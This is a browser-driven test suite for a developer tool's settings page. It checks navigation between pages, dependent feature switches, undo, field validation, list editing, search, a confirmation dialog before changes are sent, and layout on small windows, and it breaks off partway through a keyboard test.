// A settings page in a real browser: a list of pages beside one page at a time, a switch that brings what it needs,
// what will change beside it, a last look before anything is sent, and what is sent is only what changed.

import { FEATURE_IDS } from "../../index.mjs";
import assert from "node:assert/strict";
import { test } from "node:test";

import { resolveConfig } from "../../config/lib/config.mjs";
import { settingsSpec, statesOf } from "../../config/lib/settingspage.mjs";
import { click, example, FULL_MOTION, js, openPage, press, theBrowser, type, until } from "./fixtures/page-browser.mjs";

/** The settings example, opened on a page, a row, or a setting; on the overview with none. */
const exampleAt = (open) => { const { open: _, ...spec } = example("settings"); return open ? { ...spec, open } : spec; };
/** The page `wf config --ask` gives for a project with this config. */
const real = (given = {}, more = {}) => {
  const config = resolveConfig(given);
  return settingsSpec(config, statesOf(config, null), { given, ...more });
};
const at = (id) => `.set-host [data-setting="${id}"]`;
const text = (selector) => js(`document.querySelector(${JSON.stringify(selector)})?.textContent ?? null`);
const seen = (selector) => js(`[...document.querySelectorAll(${JSON.stringify(selector)})].some((el) => el.getClientRects().length > 0)`);
const goTo = (address) => click(`.set-side a[href="#${address}"]`);
const here = () => js(`location.hash`);
const heading = () => text(".set-host h2");
const flip = (id) => click(`#q-${id} [role="switch"]`);
const isOn = (id) => js(`document.querySelector('#q-${id} [role="switch"]').checked`);
const pick = (id, value) => click(`${at(id)} input[value="${value}"]`);
const changes = () => js(`[...document.querySelectorAll(".set-changes .change-name")].map((el) => el.textContent)`);
const button = () => js(`document.querySelector("footer.commit .btn.primary").textContent.replace(/Ctrl.*/, "")`);
const footer = () => click("footer.commit .btn.primary");
const looking = () => js(`document.querySelector("dialog.set-look").open`);
const apply = () => click("dialog.set-look .btn.primary");
const focused = () => js(`document.activeElement.closest("[data-setting]")?.dataset.setting ?? null`);
const inView = (selector) => `(() => { const box = document.querySelector(${JSON.stringify(selector)}).getBoundingClientRect(); return box.top >= 0 && box.top < innerHeight - 40; })()`;
/** Check what changes, apply it, and give what was sent. */
async function send(page) {
  await footer();
  assert.equal(await looking(), true, "the last look comes first");
  assert.throws(() => page.sent(), "nothing is sent before it");
  await apply();
  await until(`!document.querySelector(".receipt").hidden`, "the receipt");
  return page.sent().answers;
}
/** Load the page again, as a person does. */
async function reload() {
  await js(`window.old = true, setTimeout(() => location.reload(), 0), null`);
  await until(`!window.old && document.querySelector("footer.commit") !== null`, "the page again");
}
/** A key as the keyboard sends it, with what the browser does for it. */
async function key(name, modifiers = 0) {
  const code = { ArrowDown: 40, Enter: 13, Tab: 9 }[name];
  for (const kind of ["keyDown", "keyUp"]) await theBrowser().command("Input.dispatchKeyEvent", { type: kind, key: name, code: name, windowsVirtualKeyCode: code, modifiers, ...(name === "Enter" && kind === "keyDown" ? { text: "\r" } : {}) });
}

// --- where it opens, and going from page to page ------------------------------------

test("the page opens on an overview, with every page beside it and nothing to change", async () => {
  await openPage(exampleAt());
  assert.equal(await heading(), "Settings for the demo project");
  assert.equal(await text('.set-side [aria-current="page"] > span'), "Overview");
  assert.deepEqual(await js(`[...document.querySelectorAll(".set-side a > span:first-child")].map((el) => el.textContent)`), ["Overview", "Code review", "App driver", "End-to-end tests", "Git", "All settings"]);
  assert.deepEqual(await changes(), []);
  assert.equal(await button(), "Finish without changes");
  assert.match(await text(".set-features"), /Code review.*App driver.*End-to-end tests/);
});

test("it opens on the page asked for, with each choice saying which is now, the default, and recommended", async () => {
  await openPage(example("settings"));
  assert.equal(await heading(), "Code review");
  assert.equal(await seen(at("app.kind")), false, "one page at a time");
  assert.deepEqual(await js(`[...document.querySelectorAll('${at("review.gates.pr")} .set-opt')].map((el) => [...el.querySelectorAll(".set-tag:not([hidden])")].map((t) => t.textContent))`), [["Now", "Default"], ["★ Recommended"], []]);
  await openPage(real({}, { open: "git" }));
  assert.equal(await heading(), "Git and GitHub");
});

test("it opens on the setting asked for, its group opened, in view, and ready to change", async () => {
  await openPage(exampleAt("commits.subject"));
  assert.equal(await heading(), "Git");
  assert.equal(await js(`document.activeElement.id`), "s-git-commits.subject");
  await openPage(real({}, { open: "branches.slugMax" }), { height: 600 });
  assert.equal(await heading(), "Git and GitHub");
  assert.equal(await focused(), "branches.slugMax");
  assert.ok(await js(inView(at("branches.slugMax"))), "in view");
  assert.equal(await js(`document.querySelector('[data-group="repo"]').open`), false, "the other groups stay folded");
});

test("each page has an address of its own, and Back goes to the one before, where it was left", async () => {
  await openPage(real({}), { height: 600 });
  await goTo("p-git");
  assert.equal(await heading(), "Git and GitHub");
  assert.equal(await js(`document.activeElement.textContent`), "Git and GitHub", "the focus is on the page's heading");
  assert.match(await js(`document.title`), /Git and GitHub/);
  await js(`scrollTo({ top: 300, behavior: "instant" }), null`);
  await goTo("p-docs");
  assert.equal(await here(), "#p-docs");
  assert.equal(await js(`scrollY`), 0, "a page starts at its top");
  await js(`history.back(), null`);
  await until(`document.querySelector(".set-host h2").textContent === "Git and GitHub"`, "the page before");
  assert.equal(await js(`Math.round(scrollY)`), 300);
  await js(`history.forward(), null`);
  await until(`document.querySelector(".set-host h2").textContent === "Docs"`, "the page after");
});

test("a reload keeps the page shown, its open groups, and what was changed", async () => {
  await openPage(real({}));
  await goTo("p-git");
  await click('[data-group="names"] summary');
  await type(`${at("branches.slugMax")} input`, "33");
  await until(`/Draft saved/.test(document.querySelector("header.top").textContent)`, "the draft");
  await reload();
  assert.equal(await heading(), "Git and GitHub");
  assert.deepEqual(await js(`[...document.querySelectorAll("details.set-group")].filter((el) => el.open).map((el) => el.dataset.group)`), ["names"]);
  assert.equal(await js(`document.querySelector('${at("branches.slugMax")} input').value`), "33");
  assert.equal((await changes()).length, 1);
});

test("a draft brought back can be discarded, and that undone", async () => {
  await openPage(example("settings"));
  await pick("review.gates.pr", "deep");
  await until(`/Draft saved/.test(document.querySelector("header.top").textContent)`, "the draft");
  await reload();
  assert.deepEqual(await changes(), ["Review on every pull request"]);
  await click(".notice .btn", "Discard");
  assert.deepEqual(await changes(), []);
  assert.equal(await js(`document.querySelector('${at("review.gates.pr")} input:checked').value`), "off");
  await click(".toast button", "Undo");
  assert.deepEqual(await changes(), ["Review on every pull request"]);
});

test("the page ends where its settings do, with the page before and after at its foot", async () => {
  await openPage(example("settings"), { height: 700 });
  await goTo("p-git");
  assert.ok(await js(`document.documentElement.scrollHeight - Math.max(innerHeight, document.querySelector(".set-page").getBoundingClientRect().bottom + scrollY) < 200`), "no blank page below it");
  await click(".set-next a", "Before: End-to-end tests");
  assert.equal(await heading(), "End-to-end tests");
});

// --- switches ------------------------------------------------------------------------

test("a switch turns on what it needs, says so at both, and what must be filled in comes before the last look", async () => {
  const page = await openPage(exampleAt("e2e"));
  await flip("e2e");
  assert.deepEqual(await changes(), ["App driver", "End-to-end tests"]);
  assert.match(await text("#q-e2e .set-tie"), /Turned on, and App driver too, which it needs/);
  await until(`/End-to-end tests is on\\. App driver turned on too, as it needs it\\. 2 changes\\./.test(document.querySelector(".set-page > .sr").textContent)`, "what the switch did, said");
  await goTo("p-app");
  assert.equal(await isOn("app"), true);
  assert.match(await text("#q-app .set-tie"), /Turned on, as End-to-end tests needs it/);
  await pick("app.kind", "web");
  assert.equal(await js(`document.querySelector('${at("app.web.url")}').hidden`), false, "web asks for its address");
  await goTo("overview");
  await footer();
  assert.equal(await looking(), false);
  assert.equal(await js(`document.activeElement.id`), "s-app-app.web.url", "the gap is gone to, from wherever one is");
  assert.match(await text(`${at("app.web.url")} .field-err`), /Needed/);
  assert.match(await text(".chip-gap"), /1 to fill in first/);
  await type(`[id="s-app-app.web.url"]`, "http://localhost:3000/");
  assert.equal(await button(), "Review 4 changes");
  assert.deepEqual(await send(page), { app: { fields: { "app.kind": "web", "app.web.url": "http://localhost:3000/" } }, e2e: { fields: { "features.e2e": "on" } } });
});

test("a feature is turned on and off on the overview too, and the focus stays on its switch", async () => {
  await openPage(exampleAt());
  await js(`document.querySelector('[data-key="switch-e2e"]').focus(), null`);
  await js(`document.activeElement.click(), null`);
  assert.equal(await js(`document.activeElement.dataset.key`), "switch-e2e");
  assert.deepEqual(await js(`[...document.querySelectorAll(".set-features li")].map((el) => el.querySelector("input").checked)`), [true, true, true]);
  assert.match(await text(".set-features li:nth-child(2)"), /Turned on, as End-to-end tests needs it/);
  await click(`[data-key="switch-app"]`);
  assert.deepEqual(await changes(), [], "turned off, it takes what needs it along, and all is as it was");
  await click(`[data-key="to-app"]`);
  assert.equal(await heading(), "App driver");
  assert.equal(await js(`document.querySelector('${at("app.kind")}').disabled`), true, "the settings of a feature that is off wait for it");
});

test("a switch set by hand can go back to following, which is a change of its own, and can be taken back", async () => {
  const page = await openPage(real({ features: { review: "on" } }, { open: "review" }));
  assert.match(await text("#q-review .set-top"), /Set by hand\. Let it follow: on while the kit's plugin is on in Claude Code/);
  await click("#q-review .set-top .link", "Let it follow");
  assert.match(await text("#q-review .set-top"), /Automatic: on while the kit's plugin is on/);
  assert.deepEqual(await changes(), ["Code review"]);
  assert.match(await text(".set-changes li"), /On.*Automatic/);
  await click(".set-changes .link", "Undo");
  assert.deepEqual(await changes(), []);
  await click("#q-review .set-top .link", "Let it follow");
  assert.deepEqual(await send(page), { review: { fields: { "features.review": "auto" } } });
});

// --- changing a setting, and taking it back --------------------------------------------

test("Undo on a change, a recommendation taken, and Ctrl+Z each put things back or in place, and nothing below moves", async () => {
  await openPage(example("settings"));
  const top = () => js(`Math.round(document.querySelector(".set-next").getBoundingClientRect().top)`);
  const before = await top();
  await click(`${at("review.gates.pr")} .set-why .link`, "Set to Light");
  assert.deepEqual(await changes(), ["Review on every pull request"]);
  assert.equal(await js(`document.querySelector('${at("review.gates.pr")} input:checked').value`), "light");
  assert.equal(await top(), before, "a pick moves nothing below it");
  await click(".set-changes .link", "Undo");
  assert.deepEqual(await changes(), []);
  await pick("review.gates.pr", "deep");
  await click(`${at("review.gates.pr")} .set-undo`);
  assert.deepEqual(await changes(), []);
  await goTo("overview");
  await click('[data-group="recommended"] .btn', "Choose it");
  assert.deepEqual(await changes(), ["Review on every pull request"]);
  await js(`document.activeElement.blur(), null`);
  await press("z", { ctrl: true });
  assert.deepEqual(await changes(), []);
  await press("z", { ctrl: true, shift: true });
  assert.deepEqual(await changes(), ["Review on every pull request"]);
});

test("every recommendation can be chosen at once, as one step to undo", async () => {
  const spec = exampleAt();
  Object.assign(spec.features.find((q) => q.id === "git").fields[0], { recommended: { value: "[{scope}] ", why: "Your last commits start so." } });
  await openPage(spec);
  await click('[data-group="recommended"] .btn', "Choose these 2");
  assert.deepEqual(await changes(), ["Review on every pull request", "How a commit subject starts"]);
  assert.equal(await seen('[data-group="recommended"]'), false, "nothing is left to take");
  assert.match(await text(".toast"), /Picked 2 recommendations\. Nothing is saved yet\./);
  await click(".toast button", "Undo");
  assert.deepEqual(await changes(), []);
});

test("typing keeps what is typed, says what is wrong, and a wrong value is gone to, never sent", async () => {
  const page = await openPage(exampleAt("e2e"));
  await flip("e2e");
  const field = `[id="s-e2e-e2e.journeysPerAgent"]`;
  await js(`document.querySelector('${field}').focus(), null`);
  // What is no number stays as it was typed, and is still wrong after an undo of something else.
  await type(field, "abc");
  await goTo("p-review");
  await pick("review.gates.pr", "deep");
  await js(`document.activeElement.blur(), null`);
  await press("z", { ctrl: true });
  await goTo("p-e2e");
  assert.equal(await js(`document.querySelector('${field}').value`), "abc");
  assert.match(await text(`${at("e2e.journeysPerAgent")} .field-err`), /A number/);
  assert.ok(!(await changes()).includes("Journeys for one tester"));
  await type(field, "0");
  assert.equal(await js(`document.querySelector('${field}').getAttribute("aria-invalid")`), "true");
  assert.match(await text(`${at("e2e.journeysPerAgent")} .field-err`), /At least 1/);
  await goTo("p-git");
  await footer();
  assert.equal(await js(`document.activeElement.id`), "s-e2e-e2e.journeysPerAgent");
  assert.equal(await looking(), false);
  assert.throws(() => page.sent());
  await type(field, "12");
  assert.equal(await js(`document.querySelector('${field}').value`), "12");
  assert.ok((await changes()).includes("Journeys for one tester"));
});

test("a setting that differs from the kit's default has a way back to it, which is a change to apply", async () => {
  const page = await openPage(real({ branches: { slugMax: 30 } }, { open: "branches.slugMax" }));
  await click(`${at("branches.slugMax")} .link`, "Use the default");
  assert.equal(await js(`document.querySelector('${at("branches.slugMax")} input').value`), "40");
  assert.equal((await changes()).length, 1);
  assert.match(await text(".set-changes li"), /30.*40/);
  assert.equal(await js(`[...document.querySelectorAll('${at("branches.slugMax")} .link')].find((el) => el.textContent === "Use the default").hidden`), true, "gone once it is");
  assert.deepEqual(await send(page), { git: { fields: { "branches.slugMax": 40 } } });
});

test("a setting with no effect as things are says why, and leads to what it waits on", async () => {
  await openPage(real({}, { open: "logs.ledgerKeepFor" }));
  const note = () => text(`${at("logs.ledgerKeepFor")} .set-note:not([hidden])`);
  assert.match(await note(), /^Has no effect now: “.+” is .+\./);
  await click(`${at("logs.ledgerKeepFor")} .set-note .link`, "Go to that setting");
  assert.equal(await focused(), "logs.ledgerKeep");
  await pick("logs.ledgerKeep", "archive");
  assert.equal(await note(), null, "it has one now");
});

test("a new main branch is offered its protection, and the client board's branch to go with it", async () => {
  const page = await openPage(real({ features: { board: "on" }, board: { boardId: "123" } }, { open: "design.base" }));
  await type(`${at("design.base")} input`, "trunk");
  assert.match(await text(`${at("design.base")} .set-note`), /Anyone can commit straight to trunk/);
  await click(`${at("design.base")} .set-note .link`, "Protect trunk too");
  assert.match(await text(`${at("design.base")} .set-note`), /is still main\./);
  await click(`${at("design.base")} .set-note .link`, "Change it to trunk too");
  assert.equal(await js(`document.querySelector('${at("design.base")} .set-note').hidden`), true);
  assert.deepEqual(await send(page), { git: { fields: { "design.base": "trunk", "branches.protected": ["trunk", ...resolveConfig({}).branches.protected] } }, board: { fields: { "board.branch": "trunk" } } });
});

// --- lists ------------------------------------------------------------------------------

test("a person is added, filled in, and taken out, and asked for a role only once there are two", async () => {
  const page = await openPage(real({ people: [{ name: "Ana", handle: "ana" }] }, { open: "people" }));
  const cell = (row, column) => `[id$="-people-${row}-${column}"]`;
  const roles = () => js(`[...document.querySelectorAll('${at("people")} .set-cell.wide .set-boxes')].filter((el) => el.getClientRects().length).length`);
  assert.equal(await roles(), 0, "one person holds every role");
  await click(`${at("people")} .btn`, "Add a person");
  assert.match(await js(`document.activeElement.id`), /-people-1-name$/, "the new one is there to fill in");
  assert.equal(await roles(), 2);
  await type(cell(1, "name"), "Bo");
  await type(cell(1, "email"), "nope");
  await js(`document.querySelector('${cell(1, "email")}').focus(), document.activeElement.blur(), null`);
  assert.match(await js(`document.querySelector('${cell(1, "email")}').closest(".set-cell").textContent`), /An email address\./);
  await type(cell(1, "email"), "bo@example.com");
  await click(`${at("people")} .set-item:nth-child(1) input[value="developer"]`);
  await footer();
  assert.equal(await looking(), false, "a role nobody holds comes before the last look");
  assert.match(await text(at("people")), /Nobody has Developer\./);
  await click(`${at("people")} .set-item:nth-child(2) input[value="developer"]`);
  // What cannot be otherwise is set with it, and what follows from who reviews is offered.
  assert.deepEqual((await changes()).length, 2, "the people, and who answers the agent's questions");
  assert.match(await text(`${at("people")} .set-note`), /Only one person reviews.*Let organization admins merge past rules/);
  await footer();
  assert.match(await text("dialog.set-look"), /anyone can read them/, "what it makes public is said before it is applied");
  await click("dialog.set-look .btn", "Keep editing");
  const answers = await send(page);
  assert.deepEqual(Object.values(answers).map(({ fields }) => fields.people.map(({ name, email, roles: held }) => [name, email, held.length]))[0], [["Ana", undefined, 3], ["Bo", "bo@example.com", 1]]);
  await click(".receipt .btn", "Back to the settings");
  await click(`${at("people")} .set-item:nth-child(2) .set-gone`);
  assert.equal(await js(`document.querySelectorAll('${at("people")} .set-item').length`), 1);
  assert.match(await js(`document.activeElement.textContent`), /Add a person/, "the focus stays by the list");
});

test("a part of the project can be of a kind of its own", async () => {
  const page = await openPage(real({ kind: "web-app", areas: [{ id: "app", prefix: "APP", docs: "docs/app" }] }, { open: "areas" }));
  await click(`${at("areas")} .btn`, "+");
  await type(`[id$="-areas-1-id"]`, "pipeline");
  assert.equal(await js(`document.querySelector('[id$="-areas-1-docs"]').value`), "docs/pipeline", "its folder follows its name");
  await js(`(() => { const el = document.querySelector('[id$="-areas-1-kind"]'); el.closest("details")?.setAttribute("open", ""); el.value = "data-pipeline"; el.dispatchEvent(new Event("change", { bubbles: true })); return null; })()`);
  const answers = await send(page);
  const [areas] = Object.values(answers).map(({ fields }) => fields.areas);
  assert.equal(areas[1].kind, "data-pipeline");
  assert.equal(areas[0].kind, undefined, "the other keeps the project's");
});

test("entries whose order counts can be moved, and the focus goes with the one moved", async () => {
  const steps = ["lint", "test", "build"].map((name) => ({ name, command: `npm run ${name}` }));
  const page = await openPage(real({ check: { steps } }, { open: "check.steps" }));
  const names = () => js(`[...document.querySelectorAll('${at("check.steps")} .set-item')].map((el) => el.querySelector("input").value)`);
  assert.deepEqual(await names(), ["lint", "test", "build"]);
  await js(`[...document.querySelectorAll('${at("check.steps")} button')].find((el) => el.getAttribute("aria-label") === "Move build up").click(), null`);
  assert.deepEqual(await names(), ["lint", "build", "test"]);
  assert.equal(await js(`document.activeElement.getAttribute("aria-label")`), "Move build up");
  const answers = await send(page);
  assert.deepEqual(Object.values(answers)[0].fields["check.steps"].map(({ name }) => name), ["lint", "build", "test"]);
});

test("a role just added is there to give, and must be somebody's; one taken out is said where it is still held", async () => {
  const people = [{ name: "Ana", roles: ["owner", "designer", "reviewer"] }, { name: "Bo", roles: ["developer"] }];
  await openPage(real({ team: "team", people }, { open: "roles" }));
  const list = "owner\ndesigner\ndeveloper\nreviewer";
  const box = `${at("people")} .set-item:nth-child(2) input[value="translator"]`;
  await type(`${at("roles")} textarea`, `${list}\ntranslator`);
  await footer();
  assert.equal(await looking(), false, "nobody holds it yet");
  assert.match(await text(at("people")), /Nobody has Translator\./);
  assert.equal(await js(`document.activeElement.value`), "translator", "the box that is missing is the one to tick");
  await click(box);
  await footer();
  assert.match(await text("dialog.set-look"), /Bo: roles Developer → Developer, Translator/);
  await click("dialog.set-look .btn", "Keep editing");
  await type(`${at("roles")} textarea`, list);
  await footer();
  assert.equal(await looking(), false);
  assert.match(await text(at("people")), /Translator is not there any more\./);
  await click(box);
  assert.deepEqual(await changes(), [], "taken out of both, nothing has changed");
  assert.equal(await js(`document.querySelectorAll('${box}').length`), 0);
});

test("one person cannot be picked while two are listed, and what stops the page is where its button leads", async () => {
  await openPage(real({ team: "team", people: [{ name: "Ana", roles: ["owner", "designer", "reviewer"] }, { name: "Bo", roles: ["developer"] }] }, { open: "team" }));
  await click(`${at("team")} input[value="solo"]`);
  assert.match(await text(at("team")), /More than one person is listed/);
  assert.match(await text(".set-foot, footer"), /Go to what is missing/);
  await footer();
  assert.equal(await looking(), false);
});

test("a list with no limit is another thing than an empty one, and each can be picked", async () => {
  const page = await openPage(real({}, { open: "docs.synced" }));
  const choices = () => js(`[...document.querySelectorAll('${at("docs.synced")} > .set-line input[type="radio"]')].map((el) => el.checked)`);
  assert.deepEqual(await choices(), [true, false]);
  assert.equal(await seen(`${at("docs.synced")} .set-nullable`), false, "nothing to fill in while there is no limit");
  await click(`${at("docs.synced")} input[type="radio"][value="set"]`);
  assert.equal(await seen(`${at("docs.synced")} .set-nullable`), true);
  assert.equal((await changes()).length, 1);
  assert.equal(await js(`document.querySelectorAll('${at("docs.synced")} .set-nullable input:not(:checked)').length`), 0, "it starts from every doc, so one is left out with one press");
  await click(`${at("docs.synced")} input[type="radio"][value="unset"]`);
  assert.deepEqual(await changes(), [], "picked back, nothing changes");
  await click(`${at("docs.synced")} input[type="radio"][value="set"]`);
  const answers = await send(page);
  assert.deepEqual(Object.values(answers).map(({ fields }) => fields), [{ "docs.synced": real({}).features.flatMap((row) => row.fields).find((f) => f.id === "docs.synced").options.map((o) => o.id) }]);
});

test("a list of entries with no limit is picked, filled in, and given back its no limit", async () => {
  const page = await openPage(real({}, { open: "e2e.evals" }));
  await click(`${at("e2e.evals")} input[type="radio"][value="set"]`);
  await click(`${at("e2e.evals")} .btn`, "Add a script");
  await type(`[id$="-e2e.evals-0-script"]`, "document.title");
  assert.equal((await changes()).length, 1);
  await click(`${at("e2e.evals")} input[type="radio"][value="unset"]`);
  assert.deepEqual(await changes(), [], "no limit is what it was");
  await click(`${at("e2e.evals")} input[type="radio"][value="set"]`);
  assert.equal(await js(`document.querySelector('[id$="-e2e.evals-0-script"]').value`), "document.title", "what was filled in comes back");
  assert.deepEqual(Object.values(await send(page)).map(({ fields }) => fields), [{ "e2e.evals": [{ script: "document.title" }] }]);
});

test("a list that may hold none, once emptied, is a change to none, and is sent as it is", async () => {
  const page = await openPage(real({}, { open: "branches.protected" }));
  await type(`${at("branches.protected")} textarea`, "");
  assert.equal((await changes()).length, 1);
  assert.match(await text(".set-changes li"), /main.*none/);
  assert.deepEqual(await send(page), { git: { fields: { "branches.protected": [] } } });

  const spec = exampleAt("git");
  spec.features.find(({ id }) => id === "git").fields.push({ id: "tracks.evidence.full", label: "Parts in full", kind: "many", none: true, options: [{ id: "runs", label: "Runs", why: "a" }, { id: "plan", label: "Plan", why: "b" }], value: ["runs"], normal: ["runs"] });
  const other = await openPage(spec);
  await pick("tracks.evidence.full", "runs");
  assert.match(await text(".set-changes li"), /Parts in full.*none/);
  assert.deepEqual(await send(other), { git: { fields: { "tracks.evidence.full": [] } } });
});

// --- the last look, and sending ----------------------------------------------------------

test("everything is shown once more before it is sent, with the way back to each, and nothing is sent until then", async () => {
  const page = await openPage(example("settings"));
  await pick("review.gates.pr", "deep");
  await goTo("p-git");
  await type(`[id="s-git-commits.subject"]`, "[{scope}] ");
  await footer();
  assert.equal(await looking(), true);
  assert.equal(await js(`document.activeElement.textContent`), "2 changes to apply");
  assert.match(await text("dialog.set-look"), /Code review.*Review on every pull request.*None.*Deep.*Git.*How a commit subject starts/);
  await click("dialog.set-look .link", "Change");
  assert.equal(await looking(), false);
  assert.equal(await focused(), "review.gates.pr");
  await footer();
  await click("dialog.set-look .btn", "Keep editing");
  assert.throws(() => page.sent(), "looking sends nothing");
  // Ctrl+Enter takes the same two steps.
  await press("Enter", { ctrl: true });
  assert.equal(await looking(), true);
  assert.throws(() => page.sent());
  await press("Enter", { ctrl: true });
  await until(`!document.querySelector(".receipt").hidden`, "the receipt");
  assert.deepEqual(page.sent().answers, { review: { fields: { "review.gates.pr": "deep" } }, git: { fields: { "commits.subject": "[{scope}] " } } });
  assert.match(await text(".receipt"), /Sent: 2 changes.*None →  to Deep/);
});

test("a double click opens the last look and never sends unseen", async () => {
  const page = await openPage(example("settings"));
  await pick("review.gates.pr", "deep");
  const spot = await js(`(() => { const r = document.querySelector("footer.commit .btn.primary").getBoundingClientRect(); return { x: r.left + r.width / 2, y: r.top + r.height / 2 }; })()`);
  for (const clickCount of [1, 2]) for (const kind of ["mousePressed", "mouseReleased"]) await theBrowser().command("Input.dispatchMouseEvent", { type: kind, ...spot, button: "left", clickCount });
  assert.equal(await looking(), true);
  await new Promise((r) => setTimeout(r, 200));
  assert.throws(() => page.sent());
});

test("a second send with a change taken back does not say the first is undone", async () => {
  const page = await openPage(example("settings"));
  await pick("review.gates.pr", "light");
  await send(page);
  await click(".receipt .btn", "Back to the settings");
  await click(".set-changes .link", "Undo");
  assert.equal(await button(), "Finish without changes");
  await footer();
  await until(`/what you sent before still stands/.test(document.querySelector(".receipt").textContent)`, "what the second send does not do");
});

// --- finding a setting ---------------------------------------------------------------------

test("a setting changed in the search is changed on its page, and Escape goes back to where one was", async () => {
  await openPage(real({}));
  await goTo("p-docs");
  await js(`document.activeElement.blur(), null`);
  await press("/");
  assert.ok(await js(`document.activeElement.matches(".set-find")`), "/ goes to the search");
  await type(".set-find", "main branch");
  assert.match(await heading(), /settings? for “main branch”$/);
  assert.equal(await js(`document.querySelector(".set-hit [data-setting]").dataset.setting`), "design.base");
  assert.match(await text(".set-hit .set-where"), /^Git and GitHub › Branches, checks, and pull requests$/);
  await type(`${at("design.base")} input`, "trunk");
  assert.equal((await changes()).length, 1);
  await type(".set-find", "zebra");
  assert.match(await heading(), /^Nothing found for “zebra”$/);
  await js(`document.querySelector(".set-find").focus(), null`);
  await press("Escape");
  assert.equal(await heading(), "Docs");
  await goTo("p-git");
  assert.equal(await js(`document.querySelector('${at("design.base")} input').value`), "trunk");
  // And back again: what the page had, the search shows as it is there.
  await type(".set-find", "main branch");
  assert.equal(await js(`document.querySelector('${at("design.base")} input').value`), "trunk");
  await click(".set-hit .set-where .link", "Git and GitHub");
  assert.equal(await focused(), "design.base");
  assert.equal(await js(`document.querySelector(".set-find").value`), "");
});

test("a search finds a feature by its switch, and one that is hidden by another setting leads to that one", async () => {
  await openPage(exampleAt());
  await type(".set-find", "end-to-end tests");
  await click(".set-hit [role=switch]");
  assert.deepEqual(await changes(), ["App driver", "End-to-end tests"]);
  await type(".set-find", "address to open");
  assert.match(await text(".set-hit"), /Asked only while “Kind of app” is Web/);
  await click(".set-hit .set-note .link", "Go to that setting");
  assert.equal(await focused(), "app.kind");
});

test("a search leaves the rest of the page working: a gap is gone to, and what is typed there is kept", async () => {
  await openPage(real({}), { height: 700 });
  await type(".set-find", "longest branch");
  await type(`${at("branches.slugMax")} input`, "abc");
  await type(".set-find", "");
  assert.equal(await js(`document.querySelector(".set-side [aria-current]").getAttribute("href")`), "#overview");
  await footer();
  assert.equal(await focused(), "branches.slugMax");
  assert.equal(await heading(), "Git and GitHub");
  assert.equal(await js(`document.activeElement.value`), "abc");
});

test("a search from far down shows its results from the top", async () => {
  await openPage(real({}), { height: 700 });
  await goTo("p-board");
  await press("e");
  await js(`scrollTo({ top: document.body.scrollHeight, behavior: "instant" }), null`);
  await type(".set-find", "review");
  const top = await js(`[document.querySelector(".set-host h2").getBoundingClientRect().top, document.querySelector(".set-lead").getBoundingClientRect().bottom]`);
  assert.ok(top[0] >= top[1] - 1 && top[0] < 300, `the count is in view under the search: ${top}`);
});

test("All settings lists what is changed, what is recommended, or every one, each leading to its place", async () => {
  await openPage(real({ branches: { slugMax: 30 } }, { recommended: { "review.gates.pr": { value: "light", why: "Several people push here." } } }));
  await goTo("all");
  const rows = () => js(`[...document.querySelectorAll(".set-table.listing tbody th .link")].map((el) => el.dataset.key.slice(4))`);
  const filter = (word) => click(".set-host .seg button", word);
  assert.deepEqual(await rows(), ["branches.slugMax"]);
  assert.match(await text(".set-table.listing tbody tr"), /Git and GitHub.*30.*40/);
  await filter("Recommended");
  assert.deepEqual(await rows(), ["review.gates.pr"]);
  await filter("Everything");
  const all = await rows();
  assert.equal(all.length, new Set(all).size);
  assert.equal(all.length, real({}).topics.flatMap((page) => page.groups.flatMap((group) => group.fields)).length + FEATURE_IDS.length, "the switches too");
  assert.match(await text('.set-host .seg [aria-pressed="true"]'), new RegExp(`^Everything \\(${all.length}\\)$`));
  await click('[data-key="row-disk.minimumGb"]');
  assert.equal(await focused(), "disk.minimumGb");
});

// --- small windows, and the keyboard ---------------------------------------------------------

test("on a narrow window nothing is wider than it, on any page, and the footer's count leads to what will change", async () => {
  await openPage(real({ people: [{ name: "Ana" }, { name: "Bo" }], areas: [{ id: "app", prefix: "APP", docs: "docs/app" }], check: { steps: [{ name: "test", command: "npm test" }] } }), { width: 400, height: 800 });
  const pages = await js(`[...document.querySelectorAll(".set-side a")].map((el) => el.getAttribute("href").slice(1))`);
  for (const page of pages) {
    await goTo(page);
    await press("e");
    assert.ok(await js(`document.documentElement.scrollWidth <= innerWidth`), `${page} reaches past the window`);
  }
  await type(".set-find", "review");
  assert.ok(await js(`document.documentElement.scrollWidth <= innerWidth`), "a search reaches past the window");
  await openPage(example("settings"), { width: 400, height: 800 });
  await pick("review.gates.pr", "deep");
  await footer();
  assert.ok(await js(`(() => { const look = document.querySelector("dialog.set-look"); const box = look.getBoundingClientRect(); return box.left >= 0 && box.right <= innerWidth && look.scrollWidth <= look.clientWidth; })()`), "the last look reaches past the window");
  await click("dialog.set-look .btn", "Keep editing");
  await click(".to-changes", "1 change");
  assert.equal(await js(`document.activeElement.textContent`), "What will change");
});

test("on a narrow window the list of pages opens in the page's place, and closes once one is picked", async () => {
  await openPage(example("settings"), { width: 400, height: 800 });
  assert.deepEqual([await seen(".set-side"), await seen(".set-host")], [false, true]);
  await click(".set-pages-btn");
  assert.deepEqual([await seen(".set-side"), await seen(".set-host")], [true, false]);
  assert.equal(await js(`document.querySelector(".set-pages-btn").getAttribute("aria-expanded")`), "true");
  assert.equal(await js(`document.activeElement.textContent.startsWith("Code review")`), true, "the focus is on the page one is on");
  await click(".set-pages-btn");
  assert.deepEqual([await seen(".set-side"), await seen(".set-host")], [false, true]);
  await click(".set-pages-btn");
  await goTo("p-git");
  assert.deepEqual([await seen(".set-side"), await seen(".set-host")], [false, true]);
  assert.equal(await heading(), "Git");
});

test("on a very small window, as at a high zoom, at least half of it is the page", async () => {
  await openPage(real({}, { open: "git" }), { width: 320, height: 256 });
  await js(`scrollTo({ top: 400, behavior: "instant" }), null`);
  const share = await js(`(() => { const ys = Array.from({ length: innerHeight }, (_, y) => y); return ys.filter((y) => document.elementFromPoint(innerWidth / 2, y)?.closest(".set-host")).length / innerHeight; })()`);
  assert.ok(share >= 0.5, `${Math.round(share * 100)}% of the height`);
  assert.ok(await js(`document.documentElement.scrollWidth <= innerWidth`), "nothing reaches past it");
});

test("Tab reaches the search before any switch of the page, and Enter on a choice sends nothing", async () => {
  await openPage(example("settings"));
  await js(`document.activeElement.blur(), null`);
  const met = [];
  for (let i = 0; i < 40 && met.at(-1) !== "search"; i++) {
    await key("Tab");
    met.push(await js(`document.activeElement.matches(".set-find") ? "search" : document.activeElement.closest(".set-host") ? "page" : "before"`));
  }
  assert.equal(met.at(-1), "search");
  assert.ok(!met.includes("page"), met.join(" "));
  await js(`document.querySelector('${at("review.gates.pr")} input:checked').focus(), null`);
